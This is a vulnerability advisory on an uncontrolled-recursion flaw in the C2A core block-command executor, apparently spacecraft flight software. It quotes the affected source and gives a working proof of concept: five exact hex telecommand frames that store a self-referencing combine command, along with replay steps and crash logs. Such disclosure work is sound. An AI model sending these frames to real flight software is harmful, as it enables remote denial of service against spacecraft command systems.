### Overview

- Vendor : ISSL, The University of Tokyo
- Product : c2a-core
- Version : v3.10.1, develop commit e4bd719
- Vulnerability Class : Uncontrolled Recursion (CWE-674)

### Description

A vulnerability was identified in the block-command executor of C2A core (version 3.10.1, commit e4bd719464da7e3b2a0e6427fe9aa2ad2e973367). The affected functions are the three block-execution bodies of `src_core/TlmCmd/block_command_executor.c` — `BCE_rotate_block_cmd_()` (`:226`), `BCE_combine_block_cmd_()` (`:272`) and `BCE_timelimit_combine_block_cmd_()` (`:321`) — which execute a stored command block by copying its stored commands one by one into a reusable command packet and handing each one back to the normal command dispatcher; the ground commands `BCE_ROTATE_BLOCK` (0x0021), `BCE_COMBINE_BLOCK` (0x0022) and `BCE_TIMELIMIT_COMBINE_BLOCK` (0x0023) reach them directly. None of the three tracks recursion depth or rejects a block that references itself, although the combine documentation explicitly announces executing a block inside another block as a supported use (`block_command_executor.c:49`). A sender with telecommand access therefore turns five ordinary ground frames into unbounded recursion: clear a block, fill it with ten NOP commands, overwrite one cell with a `BCE_COMBINE_BLOCK` command naming that same block, activate the block, and combine it. Each block execution then re-enters `Cmd_BCE_COMBINE_BLOCK` through `PH_dispatch_command()` and `CA_execute_cmd()`, the call cycle has no exit condition, and the stack is exhausted — the service process dies with SIGSEGV about one second after the final frame, a remote denial of service that leaves the telecommand path down until the software is restarted. The rotate and time-limited-combine commands trigger the same recursion through their own dispatch sites (`:253` and `:356`); in the time-limited variant the step-limit check runs only after a dispatched command returns (`block_command_executor.c:365-367`), and the self-referencing command never returns, so the limit never fires. The arkedge fork (`main`, commit 2d718c0a) carries the same unguarded sites.

### Vulnerability details

The block-command facility stores ground-authored command sequences ("blocks") in the Block Command Table and executes them on demand. The three Cmd-layer wrappers validate the parameter length, read the block number and immediately call the execution body (`src_core/TlmCmd/block_command_executor.c:210-224`, `:256-270`, `:302-319`); no wrapper and no execution body performs a recursion-depth or self-reference check.

`src_core/TlmCmd/block_command_executor.c:256-270` — the `BCE_COMBINE_BLOCK` wrapper:

```c
CCP_CmdRet Cmd_BCE_COMBINE_BLOCK(const CommonCmdPacket* packet)
{
  bct_id_t block;

  if (CCP_get_param_len(packet) != SIZE_OF_BCT_ID_T)
  {
    // パラメータはブロック番号
    return CCP_make_cmd_ret_without_err_code(CCP_EXEC_ILLEGAL_LENGTH);
  }

  // パラメータを読み出し。
  ENDIAN_memcpy(&block, CCP_get_param_head(packet), SIZE_OF_BCT_ID_T);

  return BCE_combine_block_cmd_(block);
}
```

`src_core/TlmCmd/block_command_executor.c:272-297` — the combine executor loads each stored cell into the shared `BCE_packet_` and dispatches it; the loop bound is only the block length, and the dispatch result is the only stop condition:

```c
static CCP_CmdRet BCE_combine_block_cmd_(bct_id_t block)
{
  uint8_t cmd;
  uint8_t length;

  if (block >= BCT_MAX_BLOCKS) return BCT_convert_bct_ack_to_ccp_cmd_ret(BCT_INVALID_BLOCK_NO);

  length = BCT_get_bc_length(block);

  if (!BCE_is_active(block)) return CCP_make_cmd_ret_without_err_code(CCP_EXEC_ILLEGAL_CONTEXT);

  for (cmd = 0; cmd < length; ++cmd)
  {
    CCP_CmdRet cmd_ret;
    BCT_Pos pos;

    pos.block = block;
    pos.cmd = cmd;
    BCT_load_cmd(&pos, &BCE_packet_);
    cmd_ret = PH_dispatch_command(&BCE_packet_);

    if (cmd_ret.exec_sts != CCP_EXEC_SUCCESS) return cmd_ret;
  }

  return CCP_make_cmd_ret_without_err_code(CCP_EXEC_SUCCESS);
}
```

The dispatcher is the ordinary command path. `PH_dispatch_command()` forwards packets addressed to the spacecraft to `CA_execute_cmd()`, which looks the command up in the table and calls its handler:

`src_core/TlmCmd/packet_handler.c:239-243`:

```c
  if (CCP_get_apid(packet) == CCP_APID_TO_ME)
  {
    // 自分宛てのコマンドの場合は対応処理を呼び出し。
    return CA_execute_cmd(packet);
  }
```

`src_core/TlmCmd/command_analyze.c:70-82`:

```c
  cmd_func = command_analyze->cmd_table[cmd_code].cmd_func;

  if (cmd_func != NULL)
  {
    // ここで最低限のパラメタ長チェックをするが， bct_id_t など，内部定義を使っているものは各コマンド内部でもアサーションすること
    uint16_t param_len = CCP_get_param_len(packet);
    if (CA_ckeck_cmd_param_len(cmd_code, param_len) != CA_ACK_OK)
    {
      return CCP_make_cmd_ret(CCP_EXEC_ILLEGAL_LENGTH, (uint32_t)cmd_code);
    }

    return cmd_func(packet);
  }
```

A block cell holding `BCE_COMBINE_BLOCK` with its own block number therefore closes the cycle `Cmd_BCE_COMBINE_BLOCK` → `BCE_combine_block_cmd_` (`:269` to `:291`) → `PH_dispatch_command` (`packet_handler.c:242`) → `CA_execute_cmd` (`command_analyze.c:81`) → `Cmd_BCE_COMBINE_BLOCK` with no exit condition: every turn pushes another complete frame set, and the only reachable end is stack exhaustion.

`src_core/TlmCmd/block_command_table.c:486-491` — `BCT_OVERWRITE_CMD` lets a telecommand write an attacker-chosen command, target block and parameters into any cell; the raw remainder of the parameter becomes the stored command's parameter (`:509-511`):

```c
CCP_CmdRet Cmd_BCT_OVERWRITE_CMD(const CommonCmdPacket* packet)
{
  CMD_CODE cmd_id = (CMD_CODE)CCP_get_param_from_packet(packet, 0, uint16_t);
  cycle_t  ti     = (cycle_t)CCP_get_param_from_packet(packet, 1, uint32_t);
  bct_id_t block  = (bct_id_t)CCP_get_param_from_packet(packet, 2, bct_id_t);
  uint8_t  cmd    = CCP_get_param_from_packet(packet, 3, uint8_t);
```

The combine doc comment declares the nesting as intended usage (`block_command_executor.c:49`, "@note BC の内部で BC を実行する時など" — "e.g. when executing a BC inside a BC").

`src_core/TlmCmd/block_command_executor.c:226-254` — the rotate executor checks only the active flag and the rotate interval before dispatching the cell command at `:253`:

```c
static CCP_CmdRet BCE_rotate_block_cmd_(bct_id_t block)
{
  BCE_Params* bc_exe_params;
  BCT_Pos pos;

  if (block >= BCT_MAX_BLOCKS) return BCT_convert_bct_ack_to_ccp_cmd_ret(BCT_INVALID_BLOCK_NO);

  bc_exe_params = BCE_get_bc_exe_params_(block);
  if (!bc_exe_params->is_active) return CCP_make_cmd_ret_without_err_code(CCP_EXEC_ILLEGAL_CONTEXT);
  if (bc_exe_params->rotate.interval == 0) return CCP_make_cmd_ret_without_err_code(CCP_EXEC_ILLEGAL_CONTEXT);

  ++bc_exe_params->rotate.counter;
  if (bc_exe_params->rotate.counter < bc_exe_params->rotate.interval)
  {
    BCE_set_bc_exe_params_(block, bc_exe_params);
    return CCP_make_cmd_ret_without_err_code(CCP_EXEC_SUCCESS); // スキップ
  }

  bc_exe_params->rotate.counter = 0;

  ++bc_exe_params->rotate.next_cmd;
  bc_exe_params->rotate.next_cmd %= BCT_get_bc_length(block);

  BCE_set_bc_exe_params_(block, bc_exe_params);

  BCT_make_pos(&pos, block, bc_exe_params->rotate.next_cmd);
  BCT_load_cmd(&pos, &BCE_packet_);
  return PH_dispatch_command(&BCE_packet_);
}
```

The rotate arm demonstrated below stores ten rotate cells, so the modulo at `:247` runs with a nonzero divisor (10) — the fault is stack exhaustion from the dispatch cycle, not an arithmetic fault at that line.

`src_core/TlmCmd/block_command_executor.c:348-367` — the time-limited combine measures elapsed steps only after a dispatched command returns, so the limit can only curtail a block whose commands terminate:

```c
  for (cmd = 0; cmd < length; ++cmd)
  {
    CCP_CmdRet cmd_ret;
    BCT_Pos pos;

    pos.block = block;
    pos.cmd = cmd;
    BCT_load_cmd(&pos, &BCE_packet_);
    cmd_ret = PH_dispatch_command(&BCE_packet_);

    if (cmd_ret.exec_sts != CCP_EXEC_SUCCESS)
    {
      BCE_set_bc_exe_params_(block, bc_exe_params);
      return cmd_ret;
    }

    // 時間判定
    finish = TMGR_get_master_clock();
    diff = OBCT_diff_in_step(&start, &finish);
    if (diff >= limit_step)
```

The self-referencing `BCE_TIMELIMIT_COMBINE_BLOCK(0, 255)` stored in cell 0 recurses before `:365` is ever reached — it never returns, so `diff >= limit_step` is never evaluated for it and the limit cannot stop the recursion.

### PoC

The command codes in the frames below are the ones of the `src_user` configuration of the AOBC flight software repository `ut-issl/c2a-aobc` used for the reproduction. The `minimum_user` example configuration bundled with the core registers the same commands under different codes: `BCT_CLEAR_BLOCK` 0x0019 → 0x0023, `BCT_FILL_NOP` 0x001D → 0x0027, `BCT_OVERWRITE_CMD` 0x001C → 0x0026, `BCE_ACTIVATE_BLOCK_BY_ID` 0x001F → 0x0029, `BCE_COMBINE_BLOCK` 0x0022 → 0x002C.

`poc/c1_combine_r1.json` lists the five telecommand frames of the combine arm as hex strings; `poc/harness_combine.bin` is the identical byte stream with the frames concatenated (the intake delimits frames by the declared parameter length). `poc/harness_rotate.bin` with `poc/c1_rotate_r1.json` (14 frames) and `poc/harness_timelimit.bin` with `poc/c1_timelimit_r1.json` (5 frames) carry the rotate and time-limit variants; `poc/harness_ctrl_nop.bin` (4 frames) and `poc/harness_ctrl_b1eq.bin` (5 frames) are the two controls. `python poc/gen_c1_frames.py` (run from the report root) regenerates all of these files with byte checks; `poc/gdb_c1.gdb` is the GDB batch script.

Each frame is a little-endian command ID, a little-endian parameter length, then the parameter bytes; every multi-byte value inside the parameters is big-endian. The combine arm:

| step | command | frame | parameter |
|---|---|---|---|
| 1 | `BCT_CLEAR_BLOCK` (0x0019) | `190002000000` | block = 0x0000 |
| 2 | `BCT_FILL_NOP` (0x001D) | `1d0001000a` | 10 NOP cells |
| 3 | `BCT_OVERWRITE_CMD` (0x001C) | `1c000b000022000000000000000000` | see table below |
| 4 | `BCE_ACTIVATE_BLOCK_BY_ID` (0x001F) | `1f0002000000` | block = 0x0000 |
| 5 | `BCE_COMBINE_BLOCK` (0x0022) | `220002000000` | block = 0x0000 |

Parameter of step 3 (11 bytes, offsets after the 4-byte frame header):

| offset | field | value | meaning |
|---|---|---|---|
| 0-1 | inner command | `0022` | BCE_COMBINE_BLOCK |
| 2-5 | ti | `00000000` | execution time 0 |
| 6-7 | target block | `0000` | block 0 |
| 8 | target cell | `00` | cell 0 |
| 9-10 | inner parameter | `0000` | combine argument: block 0 — the self-reference |

Step 3 stores `BCE_COMBINE_BLOCK(0)` into cell 0 of block 0, and step 5 executes block 0. The frames are sent to the same service instance over the command channel, one frame per UDP datagram in the listed order, waiting for the four-byte acknowledgement between frames; the acknowledgement of the fifth frame never arrives.

Run:

```bash
./c2a_harness_asan < poc/harness_combine.bin
# frames 1-4 execute normally; frame 5 ends in "AddressSanitizer: stack-overflow" and ABORTING
gdb -batch -x poc/gdb_c1.gdb ./udp_c2a_service
# starts the command service on port 23490; send the five frames of poc/c1_combine_r1.json
# to 127.0.0.1:23490 from another terminal, as described above; the script prints the backtrace at SIGSEGV
```

### Observation

All three arms crash the service on the command channel, three runs each. For the combine arm the first four frames are acknowledged with `00000000` and the fifth is not acknowledged; the service is already terminated with SIGSEGV when the acknowledgement window has lapsed (`poc/logs/replay_results.json`, run `c1_combine_r1`):

```text
  {
   "index": 4,
   "frame": "220002000000",
   "ack": "timeout",
   "returncode_after_timeout": -11
  }
 ],
 "status": "crashed",
 "pid": 2360594,
 "failed_index": 4,
 "returncode": -11,
 "wall_ms": 1223.9382340048905,
```

Return code −11 is SIGSEGV. The rotate arm (`c1_rotate_r1`-`r3`) and the time-limit arm (`c1_timelimit_r1`-`r3`) produce `status: crashed, returncode: -11` in all six of their runs (same file).

Under the ASan build all nine runs (three arms × three repetitions) abort with a stack overflow; the printed stack is the four-function cycle of the previous section, repeating to the deepest printed frame (#250). Build-path prefixes are trimmed in the excerpt; the ASan build's line numbers are the upstream lines:

```text
==3062274==ERROR: AddressSanitizer: stack-overflow on address 0x7ffe1f553ff8 (pc 0x7bbc4fb36190 bp 0x7ffe1f554020 sp 0x7ffe1f554000 T0)
    #13 0x64266bdf5d74 in Cmd_BCE_COMBINE_BLOCK src_core/TlmCmd/block_command_executor.c:260
    #14 0x64266bdf7aba in CA_execute_cmd src_core/TlmCmd/command_analyze.c:81
    #15 0x64266bdfc496 in PH_dispatch_command src_core/TlmCmd/packet_handler.c:242
    #16 0x64266bdf6002 in BCE_combine_block_cmd_ src_core/TlmCmd/block_command_executor.c:291
    #17 0x64266bdf5dea in Cmd_BCE_COMBINE_BLOCK src_core/TlmCmd/block_command_executor.c:269
    ...
SUMMARY: AddressSanitizer: stack-overflow ../../../../src/libsanitizer/sanitizer_common/sanitizer_tls_get_addr.cpp:114 in __sanitizer::DTLS_on_tls_get_addr(void*, void*, unsigned long, unsigned long)
==3062274==ABORTING
```

Under GDB (`poc/logs/gdb_c1_stack_excerpt.log`) the service receives `Program received signal SIGSEGV, Segmentation fault.`; the requested 500-frame backtrace is full and the cycle is still running at the cap. The GDB log comes from the instrumented evidence build; its line numbers `:274`/`:296` correspond to `:269`/`:291` in the upstream sources quoted above. The attached file is an excerpt: frames #9 to #499 of the backtrace with the build-path prefixes trimmed; frames #0 to #8, which are the instrumentation's event-logging function and the library calls it makes, and its trace lines are omitted:

```text
#496 0x000055555555e79e in Cmd_BCE_COMBINE_BLOCK (
    packet=0x5555555f7720 <BCE_packet_>)
    at src_core/TlmCmd/block_command_executor.c:274
#497 0x000055555555f1da in CA_execute_cmd (packet=0x5555555f7720 <BCE_packet_>)
    at src_core/TlmCmd/command_analyze.c:81
#498 0x00005555555611d3 in PH_dispatch_command (
    packet=0x5555555f7720 <BCE_packet_>)
    at src_core/TlmCmd/packet_handler.c:242
#499 0x000055555555e84e in BCE_combine_block_cmd_ (block=0)
    at src_core/TlmCmd/block_command_executor.c:296
```

Two controls confirm the crash requires the self-reference. Combining an activated block that contains only the ten NOP commands (`poc/harness_ctrl_nop.bin`) and the five-frame overwrite sequence whose stored rotate cell targets a different block (`poc/harness_ctrl_b1eq.bin`) both finish with every frame acknowledged, and the service stays alive through the five-second observation window (`c1_ctrl_nop_r1` and `c1_ctrl_b1eq_r1` in `poc/logs/replay_results.json`); the ASan runs of both controls end normally:

```text
[harness] frames_total=4 result=NORMAL_EXIT
[harness] frames_total=5 result=NORMAL_EXIT
```

The crash therefore requires a stored command that re-enters its own block; with a non-self-referencing cell the same dispatch sites execute and the service keeps running. A single five-frame sequence from an unauthenticated telecommand sender crashes the flight software process.

### References

- https://github.com/ut-issl/c2a-core (C2A core upstream)
- https://github.com/arkedge/c2a-core (arkedge fork; `main` at commit 2d718c0a shows the same sites)
